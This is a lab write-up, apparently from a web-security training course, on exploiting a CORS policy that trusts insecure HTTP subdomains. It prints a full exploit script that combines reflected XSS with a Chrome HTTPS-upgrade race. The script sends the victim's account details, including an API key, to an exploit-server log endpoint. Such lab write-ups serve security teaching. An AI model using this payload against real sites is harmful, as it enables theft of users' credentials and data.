# Lab 3 — CORS: CORS vulnerability with trusted insecure protocols

**Level:** Expert | **Status:** Solved

## The vulnerability

The server's origin allow-list trusts all subdomains of the lab's own domain **regardless of scheme** — `http://stock.LAB-ID...` is trusted exactly the same as `https://stock.LAB-ID...`.

The lab's own Hint spells out the real-world angle: in the wild, this would be exploited with a genuine **man-in-the-middle (MITM)** attack — sitting on the victim's network path and injecting JavaScript into the plaintext of any `http://` response on a trusted subdomain, since unencrypted traffic can be read and rewritten freely by anyone on the path. The lab environment can't actually MITM the simulated victim, so it needs a different way to get attacker-controlled JS running on an insecure subdomain.

## Finding the piece that replaces MITM

A **"Check stock"** feature lives on a dedicated `stock.<lab-id>` subdomain, reachable over plain HTTP, whose `productId` parameter is reflected completely unescaped in the response — a straightforward XSS. That subdomain also sends `X-Frame-Options: SAMEORIGIN`, so it can't simply be framed; it has to be loaded as a top-level navigation.

## The real obstacle: Chrome auto-upgrades HTTP to HTTPS

Just navigating to the insecure XSS URL doesn't work — Chrome tries to auto-upgrade `http://` navigations to `https://` wherever it can, which defeats the whole point (the XSS needs to run under the *insecure* origin specifically, since that's what the CORS config trusts regardless of protocol).

## The bypass: a genuine Chrome race condition

This part is documented security research, not something derivable by probing — used the official solution directly, same treatment given to the DOM clobbering EXPERT labs earlier.

Chrome tracks URLs that recently **failed** to auto-upgrade to HTTPS. The script:

1. Opens the insecure XSS URL in a popup via `window.open()` — this deliberately fails/gets blocked attempting the HTTPS upgrade.
2. After a 3-second delay, navigates that popup to `/exploit?race`, reloading the same script in "race" mode.
3. That mode builds an iframe, waits ~50ms, then fires a `history.back()` navigation in the iframe back to the **exact same** insecure URL — and because Chrome just tried (and failed) to upgrade that specific URL moments earlier, it skips the upgrade attempt this second time and loads it as genuine plain HTTP, letting the embedded XSS execute with the insecure subdomain's own (trusted) origin.

```html
<script>
    var xss = "http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true); req.withCredentials = true;req.send();function reqListener() {location='https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?key='%2bthis.responseText; };%3c/script>&storeId=1";
    if (window == top && location.search == '?race') {
        var f = document.createElement('iframe');
        f.src = '/exploit?a';
        document.documentElement.appendChild(f);
        onload = function() {
            setTimeout(function() {
                f.onload = function() {
                    f.onload = null;
                    location = xss;
                    f.contentWindow.history.back();
                };
                f.contentWindow.location = '/exploit?b';
            }, 50);
        };
    } else if (window == top) {
        var w = window.open(xss);
        setTimeout(function() { w.location = '/exploit?race'; }, 3000);
    }
</script>
```

The embedded XSS payload is the same exfiltration pattern as the previous two CORS labs — `XMLHttpRequest` to `/accountDetails` with `withCredentials = true`, then on load, redirect to the exploit server's own `/log?key=<response>` — just via `XMLHttpRequest` instead of `fetch` this time.

## Result

Delivered to the victim exactly as given in the official solution (only the lab ID and exploit server ID substituted). Confirmed working on the first delivery — the admin's full `/accountDetails` JSON response, including their `apikey`, showed up in the exploit server's Access Log against the victim's real IP.

## General lesson

A CORS config that trusts a domain "regardless of protocol" is exploitable even without a real MITM position, **if** there's some other way to get attacker-controlled JS running under that domain's insecure (HTTP) variant. And browsers' own HTTPS-upgrade bookkeeping can sometimes be raced — forcing a plain-HTTP load of a URL that would otherwise always get silently upgraded — a genuinely clever piece of applied browser-internals knowledge rather than a web-app bug in the traditional sense.

---

[← Lab 2](./lab-02.md) · [All CORS labs](./README.md)
